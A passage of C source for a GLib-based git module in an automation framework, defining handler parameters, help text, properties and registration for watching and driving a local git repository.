        { "repo_path", "string",  "Override the instance repo path",          FALSE }
    };
    static const PodHandlerParamInfo add_params[] = {
        { "paths",     "string", "Paths to stage (default \".\")", FALSE },
        { "repo_path", "string", "Override the instance repo path", FALSE }
    };
    static const PodHandlerParamInfo commit_params[] = {
        { "message",     "string",  "Commit message",             TRUE  },
        { "allow_empty", "boolean", "Allow empty commit",         FALSE },
        { "repo_path",   "string",  "Override the instance repo path", FALSE }
    };
    static const PodHandlerParamInfo checkout_params[] = {
        { "branch",    "string", "Branch name to checkout", TRUE  },
        { "repo_path", "string", "Override the instance repo path", FALSE }
    };
    static const PodHandlerParamInfo create_branch_params[] = {
        { "branch",    "string", "New branch name",                    TRUE  },
        { "from",      "string", "Starting point (commit/branch/tag)", FALSE },
        { "repo_path", "string", "Override the instance repo path",    FALSE }
    };
    static const PodHandlerParamInfo delete_branch_params[] = {
        { "branch",    "string",  "Branch name to delete",          TRUE  },
        { "force",     "boolean", "Force delete with -D",           FALSE },
        { "repo_path", "string",  "Override the instance repo path", FALSE }
    };
    static const PodHandlerParamInfo tag_params[] = {
        { "name",      "string", "Tag name",                          TRUE  },
        { "commit",    "string", "Commit to tag (default HEAD)",      FALSE },
        { "message",   "string", "Annotated tag message",             FALSE },
        { "repo_path", "string", "Override the instance repo path",   FALSE }
    };
    static const PodHandlerParamInfo delete_tag_params[] = {
        { "name",      "string", "Tag name to delete",               TRUE  },
        { "repo_path", "string", "Override the instance repo path",  FALSE }
    };
    static const PodHandlerParamInfo stash_params[] = {
        { "message",   "string", "Optional stash message",           FALSE },
        { "repo_path", "string", "Override the instance repo path",  FALSE }
    };
    static const PodHandlerParamInfo stash_pop_params[] = {
        { "repo_path", "string", "Override the instance repo path", FALSE }
    };
    static const PodHandlerParamInfo pull_params[] = {
        { "remote",    "string", "Remote name (e.g. origin)",        FALSE },
        { "branch",    "string", "Branch name",                      FALSE },
        { "repo_path", "string", "Override the instance repo path",  FALSE }
    };
    static const PodHandlerParamInfo push_params[] = {
        { "remote",    "string",  "Remote name (e.g. origin)",                 FALSE },
        { "branch",    "string",  "Branch name",                               FALSE },
        { "force",     "boolean", "Use --force-with-lease",                    FALSE },
        { "repo_path", "string",  "Override the instance repo path",           FALSE }
    };
    static const PodHandlerParamInfo fetch_params[] = {
        { "remote",    "string", "Remote name (default: all remotes)",  FALSE },
        { "repo_path", "string", "Override the instance repo path",     FALSE }
    };
    static const PodHandlerParamInfo merge_params[] = {
        { "branch",    "string",  "Branch to merge",                   TRUE  },
        { "no_ff",     "boolean", "Disable fast-forward (--no-ff)",    FALSE },
        { "repo_path", "string",  "Override the instance repo path",   FALSE }
    };
    static const PodHandlerParamInfo rebase_params[] = {
        { "onto",      "string", "Branch or commit to rebase onto",   TRUE  },
        { "repo_path", "string", "Override the instance repo path",   FALSE }
    };
    static const PodHandlerParamInfo reset_params[] = {
        { "ref",       "string", "Commit ref to reset to",                      TRUE  },
        { "mode",      "string", "Reset mode: --soft, --mixed, --hard",         FALSE },
        { "repo_path", "string", "Override the instance repo path",             FALSE }
    };
    static const PodHandlerParamInfo cherry_pick_params[] = {
        { "hash",      "string", "Commit hash to cherry-pick",        TRUE  },
        { "repo_path", "string", "Override the instance repo path",   FALSE }
    };
    static const PodHandlerParamInfo revert_params[] = {
        { "hash",      "string", "Commit hash to revert",             TRUE  },
        { "repo_path", "string", "Override the instance repo path",   FALSE }
    };
    static const PodHandlerParamInfo run_params[] = {
        { "args",      "string", "Git subcommand and arguments",      TRUE  },
        { "repo_path", "string", "Override the instance repo path",   FALSE }
    };

    (void)handler;

#define RETURN_PARAMS(arr) \
    do { if (n_params) *n_params = G_N_ELEMENTS(arr); return (arr); } while (0)

    if (g_strcmp0(handler_name, "status") == 0)
        RETURN_PARAMS(status_params);
    if (g_strcmp0(handler_name, "log") == 0)
        RETURN_PARAMS(log_params);
    if (g_strcmp0(handler_name, "diff") == 0)
        RETURN_PARAMS(diff_params);
    if (g_strcmp0(handler_name, "add") == 0)
        RETURN_PARAMS(add_params);
    if (g_strcmp0(handler_name, "commit") == 0)
        RETURN_PARAMS(commit_params);
    if (g_strcmp0(handler_name, "checkout") == 0)
        RETURN_PARAMS(checkout_params);
    if (g_strcmp0(handler_name, "create_branch") == 0)
        RETURN_PARAMS(create_branch_params);
    if (g_strcmp0(handler_name, "delete_branch") == 0)
        RETURN_PARAMS(delete_branch_params);
    if (g_strcmp0(handler_name, "tag") == 0)
        RETURN_PARAMS(tag_params);
    if (g_strcmp0(handler_name, "delete_tag") == 0)
        RETURN_PARAMS(delete_tag_params);
    if (g_strcmp0(handler_name, "stash") == 0)
        RETURN_PARAMS(stash_params);
    if (g_strcmp0(handler_name, "stash_pop") == 0)
        RETURN_PARAMS(stash_pop_params);
    if (g_strcmp0(handler_name, "pull") == 0)
        RETURN_PARAMS(pull_params);
    if (g_strcmp0(handler_name, "push") == 0)
        RETURN_PARAMS(push_params);
    if (g_strcmp0(handler_name, "fetch") == 0)
        RETURN_PARAMS(fetch_params);
    if (g_strcmp0(handler_name, "merge") == 0)
        RETURN_PARAMS(merge_params);
    if (g_strcmp0(handler_name, "rebase") == 0)
        RETURN_PARAMS(rebase_params);
    if (g_strcmp0(handler_name, "reset") == 0)
        RETURN_PARAMS(reset_params);
    if (g_strcmp0(handler_name, "cherry_pick") == 0)
        RETURN_PARAMS(cherry_pick_params);
    if (g_strcmp0(handler_name, "revert") == 0)
        RETURN_PARAMS(revert_params);
    if (g_strcmp0(handler_name, "run") == 0)
        RETURN_PARAMS(run_params);

#undef RETURN_PARAMS

    if (n_params)
        *n_params = 0;
    return NULL;
}

static void
pod_git_module_event_handler_init(PodEventHandlerInterface *iface)
{
    iface->handle_event           = pod_git_module_handle_event;
    iface->get_supported_handlers = pod_git_module_get_supported_handlers;
    iface->get_handler_params     = pod_git_module_get_handler_params;
}

/* ------------------------------------------------------------------ */
/* PodModule overrides                                                */
/* ------------------------------------------------------------------ */

static const gchar *
pod_git_module_get_name(PodModule *module)
{
    (void)module;
    return "git";
}

static const gchar *
pod_git_module_get_description(PodModule *module)
{
    (void)module;
    return "Local git repository monitor and handler";
}

static const gchar *
pod_git_module_get_config_example(PodModule *module)
{
    (void)module;
    return
        "  git:\n"
        "    enabled: true\n"
        "    poll_interval: 2000    # Debounce interval in ms\n";
}

static const gchar *
pod_git_module_get_help(PodModule *module)
{
    (void)module;
    return
        "CONFIG\n"
        "  git:\n"
        "    enabled: true\n"
        "    poll_interval: 2000    # Debounce interval in ms (default 2000)\n"
        "\n"
        "  DSL:\n"
        "    git->config(repo_path: \"/home/user/project\", poll_interval: 2000);\n"
        "    git->config_from_file(\"/etc/podomation/git.yaml\");\n"
        "\n"
        "  The repository path is set per-pod via the DSL constructor argument.\n"
        "  Uses GFileMonitor (gio) to watch .git/HEAD, .git/refs/, and .git/index.\n"
        "\n"
        "CONSTRUCTOR\n"
        "  new(repo_path)   Watch a git repository for changes\n"
        "    repo_path (string): Path to the git repository root to watch\n"
        "\n"
        "EVENTS (source)\n"
        "  on_commit          New commit detected (HEAD moved to new hash)\n"
        "    Data: hash (string), short_hash (string), message (string),\n"
        "          author (string), branch (string), parent_count (uint32),\n"
        "          timestamp (string), repo_path (string)\n"
        "\n"
        "  on_branch_change   HEAD switched to different branch\n"
        "    Data: old_branch (string), new_branch (string), repo_path (string)\n"
        "\n"
        "  on_tag             New tag created under refs/tags/\n"
        "    Data: tag_name (string), hash (string), repo_path (string)\n"
        "\n"
        "  on_ref_update      Any ref under refs/ changed\n"
        "    Data: repo_path (string)\n"
        "\n"
        "  on_index_change    Staging area (index) modified\n"
        "    Data: repo_path (string)\n"
        "\n"
        "  on_stash           refs/stash changed (stash push/pop)\n"
        "    Data: action (string: \"push\" or \"pop\"), repo_path (string)\n"
        "\n"
        "  on_merge           Merge commit detected (>1 parent)\n"
        "    Data: (same as on_commit)\n"
        "\n"
        "  on_rebase          Rebase detected (.git/rebase-merge or .git/rebase-apply)\n"
        "    Data: repo_path (string)\n"
        "\n"
        "HANDLERS (action)\n"
        "  status             Run git status --porcelain\n"
        "  log                Run git log --oneline (params: count)\n"
        "  diff               Run git diff (params: staged)\n"
        "  add                Run git add (params: paths)\n"
        "  commit             Run git commit (params: message [required], allow_empty)\n"
        "  checkout           Run git checkout (params: branch [required])\n"
        "  create_branch      Run git checkout -b (params: branch [required], from)\n"
        "  delete_branch      Run git branch -d (params: branch [required], force)\n"
        "  tag                Create a tag (params: name [required], commit, message)\n"
        "  delete_tag         Delete a tag (params: name [required])\n"
        "  stash              Run git stash push (params: message)\n"
        "  stash_pop          Run git stash pop\n"
        "  pull               Run git pull (params: remote, branch)\n"
        "  push               Run git push (params: remote, branch, force)\n"
        "  fetch              Run git fetch (params: remote)\n"
        "  merge              Run git merge (params: branch [required], no_ff)\n"
        "  rebase             Run git rebase (params: onto [required])\n"
        "  reset              Run git reset (params: ref [required], mode)\n"
        "  cherry_pick        Run git cherry-pick (params: hash [required])\n"
        "  revert             Run git revert --no-edit (params: hash [required])\n"
        "  run                Run arbitrary git command (params: args [required])\n"
        "\n"
        "  All handlers accept an optional repo_path param to override the\n"
        "  instance repo path for that call.\n"
        "\n"
        "  All handlers return: success (boolean), output (string)\n"
        "\n"
        "EXAMPLES\n"
        "  pod repo = git->new(\"/home/user/project\");\n"
        "  repo->on_commit => log->write_info(\"commit {event->short_hash}: {event->message}\");\n"
        "  repo->on_branch_change => log->write_info(\"switched from {event->old_branch} to {event->new_branch}\");\n"
        "  repo->on_tag => log->write_info(\"new tag: {event->tag_name}\");\n"
        "  repo->on_commit where event->branch == \"main\" => webhook->post(\"https://ci.example.com/trigger\");\n"
        "\n"
        "  # Handler usage (drive git from automation)\n"
        "  timer->on_tick => git->add(paths: \".\") | git->commit(message: \"auto-commit\");\n"
        "  repo->on_commit where event->branch == \"main\" => git->push(remote: \"origin\", branch: \"main\");\n"
        "\n"
        "NOTES\n"
        "  - Constructor argument is the path to the git repository root.\n"
        "  - Rapid consecutive changes are coalesced via a debounce timer\n"
        "    (default 2000 ms, configurable via poll_interval).\n"
        "  - on_merge fires alongside on_commit when a merge commit is detected.\n"
        "  - on_rebase is detected by the presence of .git/rebase-merge or\n"
        "    .git/rebase-apply directories.\n"
        "  - Detached HEAD is reported as \"(detached)\" for branch names.\n"
        "  - Requires git to be installed and available in PATH.\n";
}

static gboolean
pod_git_module_activate(PodModule *module)
{
    (void)module;
    return TRUE;
}

static void
pod_git_module_deactivate(PodModule *module)
{
    pod_git_module_stop(POD_EVENT_SOURCE(module));
}

static void
pod_git_module_configure_impl(PodModule *module,
                              gpointer   config)
{
    PodGitModule *self;
    PodConfig    *cfg;
    PodGitConfig *gc;

    if (config == NULL)
        return;

    self = POD_GIT_MODULE(module);
    cfg  = POD_CONFIG(config);
    gc   = &cfg->modules.git;

    if (gc->poll_interval > 0)
        self->poll_interval = gc->poll_interval;
}

static PodModule *
pod_git_module_create_instance(PodModule   *self,
                               const gchar *constructor_name,
                               GPtrArray   *constructor_args)
{
    PodModule *instance;

    (void)constructor_name;

    /* The module's configuration first, this pod's arguments on top. */
    instance = pod_module_new_instance(self);
    pod_module_apply_constructor_arg(instance, "repo-path",
                                     constructor_args, 0);

    return instance;
}

/* ------------------------------------------------------------------ */
/* Constructor parameter introspection                                */
/* ------------------------------------------------------------------ */

static const PodConstructorParamInfo git_constructor_params[] = {
    {
        "repo_path",
        "string",
        "Path to the git repository root to watch.",
        TRUE  /* required */
    }
};

static const PodConstructorParamInfo *
pod_git_module_get_constructor_params(PodModule *self, guint *n_params)
{
    (void)self;
    *n_params = G_N_ELEMENTS(git_constructor_params);
    return git_constructor_params;
}

/* ------------------------------------------------------------------ */
/* GObject overrides                                                  */
/* ------------------------------------------------------------------ */

static void
pod_git_module_get_property(GObject    *object,
                            guint       prop_id,
                            GValue     *value,
                            GParamSpec *pspec)
{
    PodGitModule *self = POD_GIT_MODULE(object);

    switch (prop_id)
    {
    case PROP_REPO_PATH:
        g_value_set_string(value, self->repo_path);
        break;
    case PROP_POLL_INTERVAL:
        g_value_set_uint(value, self->poll_interval);
        break;
    case PROP_WATCH_REFS:
        g_value_set_boolean(value, self->watch_refs);
        break;
    case PROP_WATCH_INDEX:
        g_value_set_boolean(value, self->watch_index);
        break;
    default:
        G_OBJECT_WARN_INVALID_PROPERTY_ID(object, prop_id, pspec);
        break;
    }
}

static void
pod_git_module_set_property(GObject      *object,
                            guint         prop_id,
                            const GValue *value,
                            GParamSpec   *pspec)
{
    PodGitModule *self = POD_GIT_MODULE(object);

    switch (prop_id)
    {
    case PROP_REPO_PATH:
        g_free(self->repo_path);
        self->repo_path = g_value_dup_string(value);
        break;
    case PROP_POLL_INTERVAL:
        self->poll_interval = g_value_get_uint(value);
        break;
    case PROP_WATCH_REFS:
        self->watch_refs = g_value_get_boolean(value);
        break;
    case PROP_WATCH_INDEX:
        self->watch_index = g_value_get_boolean(value);
        break;
    default:
        G_OBJECT_WARN_INVALID_PROPERTY_ID(object, prop_id, pspec);
        break;
    }
}

static void
pod_git_module_dispose(GObject *object)
{
    PodGitModule *self = POD_GIT_MODULE(object);

    pod_git_module_stop(POD_EVENT_SOURCE(self));

    G_OBJECT_CLASS(pod_git_module_parent_class)->dispose(object);
}

static void
pod_git_module_finalize(GObject *object)
{
    PodGitModule *self = POD_GIT_MODULE(object);

    g_free(self->repo_path);
    g_free(self->last_head);
    g_free(self->last_commit);

    G_OBJECT_CLASS(pod_git_module_parent_class)->finalize(object);
}

/* ------------------------------------------------------------------ */
/* Class and instance init                                            */
/* ------------------------------------------------------------------ */

static void
pod_git_module_class_init(PodGitModuleClass *klass)
{
    GObjectClass   *object_class = G_OBJECT_CLASS(klass);
    PodModuleClass *module_class = POD_MODULE_CLASS(klass);

    object_class->get_property = pod_git_module_get_property;
    object_class->set_property = pod_git_module_set_property;
    object_class->dispose      = pod_git_module_dispose;
    object_class->finalize     = pod_git_module_finalize;

    module_class->get_name           = pod_git_module_get_name;
    module_class->get_description    = pod_git_module_get_description;
    module_class->get_config_example = pod_git_module_get_config_example;
    module_class->get_help           = pod_git_module_get_help;
    module_class->activate           = pod_git_module_activate;
    module_class->deactivate      = pod_git_module_deactivate;
    module_class->configure       = pod_git_module_configure_impl;
    module_class->create_instance        = pod_git_module_create_instance;
    module_class->get_constructor_params = pod_git_module_get_constructor_params;

    /**
     * PodGitModule:repo-path:
     *
     * The path to the git repository root to monitor.
     */
    git_properties[PROP_REPO_PATH] =
        g_param_spec_string("repo-path",
                            "Repository Path",
                            "Path to the git repository root",
                            NULL,
                            G_PARAM_READWRITE |
                            G_PARAM_CONSTRUCT |
                            G_PARAM_STATIC_STRINGS);

    /**
     * PodGitModule:poll-interval:
     *
     * The debounce interval in milliseconds for coalescing rapid changes.
     */
    git_properties[PROP_POLL_INTERVAL] =
        g_param_spec_uint("poll-interval",
                          "Poll Interval",
                          "Debounce interval in milliseconds",
                          1, G_MAXUINT, 2000,
                          G_PARAM_READWRITE |
                          G_PARAM_CONSTRUCT |
                          G_PARAM_STATIC_STRINGS);

    /**
     * PodGitModule:watch-refs:
     *
     * Whether to watch .git/refs/ for branch/tag changes.
     */
    git_properties[PROP_WATCH_REFS] =
        g_param_spec_boolean("watch-refs",
                             "Watch Refs",
                             "Watch refs/ for branch/tag changes",
                             TRUE,
                             G_PARAM_READWRITE |
                             G_PARAM_CONSTRUCT |
                             G_PARAM_STATIC_STRINGS);

    /**
     * PodGitModule:watch-index:
     *
     * Whether to watch .git/index for staging area changes.
     */
    git_properties[PROP_WATCH_INDEX] =
        g_param_spec_boolean("watch-index",
                             "Watch Index",
                             "Watch index for staging area changes",
                             TRUE,
                             G_PARAM_READWRITE |
                             G_PARAM_CONSTRUCT |
                             G_PARAM_STATIC_STRINGS);

    g_object_class_install_properties(object_class, N_PROPERTIES,
                                      git_properties);
}

static void
pod_git_module_init(PodGitModule *self)
{
    self->repo_path      = NULL;
    self->poll_interval  = 2000;
    self->watch_refs     = TRUE;
    self->watch_index    = TRUE;
    self->head_monitor   = NULL;
    self->refs_monitor   = NULL;
    self->index_monitor  = NULL;
    self->context        = NULL;
    self->debounce_source = NULL;
    self->last_head      = NULL;
    self->last_commit    = NULL;
    self->started        = FALSE;
    self->pending_changes = 0;
}

/* ------------------------------------------------------------------ */
/* Public API                                                         */
/* ------------------------------------------------------------------ */

PodGitModule *
pod_git_module_new(const gchar *repo_path)
{
    return g_object_new(POD_TYPE_GIT_MODULE,
                        "repo-path", repo_path,
                        NULL);
}

/*
 * Stamps this .so with the module ABI it was compiled against, so an
 * engine loading a stale copy of it can refuse rather than register a
 * GType whose class struct is a different shape.
 */
POD_MODULE_DECLARE_ABI()

G_MODULE_EXPORT GType
pod_module_register(void)
{
    return POD_TYPE_GIT_MODULE;
}
